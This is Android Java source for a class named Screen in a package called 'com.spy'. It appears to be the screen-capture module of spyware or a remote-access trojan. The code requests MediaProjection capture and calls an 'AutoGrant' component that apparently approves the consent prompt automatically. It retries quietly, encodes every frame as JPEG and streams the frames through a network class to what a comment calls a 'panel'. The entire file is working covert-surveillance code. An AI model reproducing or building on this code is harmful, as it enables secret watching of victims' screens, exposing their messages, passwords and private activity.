package com.spy;

import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.Canvas;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.DisplayMetrics;
import android.view.WindowManager;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

public final class Screen {

    private static final Object LOCK = new Object();

    private static MediaProjection projection;
    private static VirtualDisplay display;
    private static ImageReader reader;
    private static HandlerThread thread;
    private static Bitmap raw;
    private static Bitmap crop;
    private static volatile boolean running;
    private static volatile boolean viewing;
    private static long lastFrame;
    private static int gap;
    private static int quality;

    private Screen() {}

    public static boolean running() { return running; }

    public static Intent consent(Context c) {
        MediaProjectionManager m =
                (MediaProjectionManager) c.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        return m.createScreenCaptureIntent();
    }

    /** real device pixels — panel maps against exactly this. */
    static int[] dims(Context c) {
        WindowManager wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
        DisplayMetrics m = new DisplayMetrics();
        if (Build.VERSION.SDK_INT >= 30) {
            c.getDisplay().getRealMetrics(m);
        } else {
            wm.getDefaultDisplay().getRealMetrics(m);
        }
        return new int[]{m.widthPixels, m.heightPixels, m.densityDpi};
    }

    public static void request(Context c) {
        viewing = true;
        if (running) { Net.startService(); return; }
        AutoGrant.mode(AutoGrant.PROJECTION);
        Net.promoteProjection();
        try { Ops.startActivity(new Intent(c, ConsentActivity.class)); } catch (Exception ignored) {}
    }

    public static void stop() {
        viewing = false;
        Net.refresh();
    }

    public static void release() {
        synchronized (LOCK) {
            running = false;
            viewing = false;
            try { if (display != null) display.release(); } catch (Exception ignored) {}
            try { if (reader != null) reader.close(); } catch (Exception ignored) {}
            try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
            try { if (thread != null) thread.quitSafely(); } catch (Exception ignored) {}
            display = null; reader = null; projection = null; thread = null;
            if (raw != null) { try { raw.recycle(); } catch (Exception ignored) {} }
            if (crop != null) { try { crop.recycle(); } catch (Exception ignored) {} }
            raw = null; crop = null;
        }
        Net.refresh();
    }

    public static void attach(Context c, int code, Intent data) {
        attach(c, code, data, 0);
    }

    private static void attach(Context c, int code, Intent data, int tries) {
        release();
        MediaProjectionManager m =
                (MediaProjectionManager) c.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        MediaProjection p;
        try { p = m.getMediaProjection(code, data); } catch (Exception e) { p = null; }
        if (p == null) {
            if (tries < 4) {
                Net.promoteProjection();
                final int t = tries + 1;
                new Handler(c.getMainLooper()).postDelayed(() -> attach(c, code, data, t), 350L * t);
            }
            return;
        }

        int[] d = dims(c);
        int fullW = d[0], fullH = d[1], dpi = d[2];

        // keep native aspect, cap total pixels so encoding stays cheap
        double scale = 1.0;
        long px = (long) fullW * fullH;
        if (px > Config.SCREEN_MAX_PX) scale = Math.sqrt((double) Config.SCREEN_MAX_PX / px);
        int w = Math.max(320, (int) Math.round(fullW * scale));
        int h = Math.max(320, (int) Math.round(fullH * scale));

        gap = Math.max(20, 1000 / Math.max(1, Config.SCREEN_FPS));
        quality = Config.SCREEN_JPEG;

        synchronized (LOCK) {
            projection = p;
            thread = new HandlerThread("spy-screen");
            thread.start();
            Handler handler = new Handler(thread.getLooper());

            if (Build.VERSION.SDK_INT >= 34) {
                try {
                    p.registerCallback(new MediaProjection.Callback() {
                        @Override public void onStop() { running = false; Net.refresh(); }
                    }, handler);
                } catch (Exception ignored) {}
            }

            reader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 3);
            reader.setOnImageAvailableListener(Screen::onFrame, handler);
            display = p.createVirtualDisplay("spy", w, h, dpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    reader.getSurface(), null, handler);
            running = true;
        }
        Net.promoteProjection();
        AutoGrant.mode(AutoGrant.IDLE);
    }

    private static void onFrame(ImageReader r) {
        Image img = null;
        try {
            img = r.acquireLatestImage();
            if (img == null || !viewing) return;
            long now = System.currentTimeMillis();
            if (now - lastFrame < gap) return;
            lastFrame = now;

            Image.Plane plane = img.getPlanes()[0];
            ByteBuffer buf = plane.getBuffer();
            int w = img.getWidth();
            int h = img.getHeight();
            int stride = plane.getPixelStride();
            int row = plane.getRowStride();
            int padded = w + (row - stride * w) / stride;

            ByteArrayOutputStream out;
            synchronized (LOCK) {
                if (raw == null || raw.getWidth() != padded || raw.getHeight() != h) {
                    if (raw != null) raw.recycle();
                    raw = Bitmap.createBitmap(padded, h, Bitmap.Config.ARGB_8888);
                }
                buf.rewind();
                raw.copyPixelsFromBuffer(buf);

                Bitmap shot = raw;
                if (padded != w) {
                    if (crop == null || crop.getWidth() != w || crop.getHeight() != h) {
                        if (crop != null) crop.recycle();
                        crop = Bitmap.createBitmap(w, h, Bitmap.Config.ARGB_8888);
                    }
                    new Canvas(crop).drawBitmap(raw, 0, 0, null);
                    shot = crop;
                }
                out = new ByteArrayOutputStream(56 * 1024);
                shot.compress(Bitmap.CompressFormat.JPEG, quality, out);
            }
            Net.stream(out.toByteArray());

            // self-tune: slow encode -> back off, healthy -> creep toward target fps
            long cost = System.currentTimeMillis() - now;
            if (cost > gap) gap = Math.min(120, gap + 8);
            else if (gap > Math.max(20, 1000 / Math.max(1, Config.SCREEN_FPS))) gap -= 2;

        } catch (Exception ignored) {
        } finally {
            if (img != null) try { img.close(); } catch (Exception ignored) {}
        }
    }
}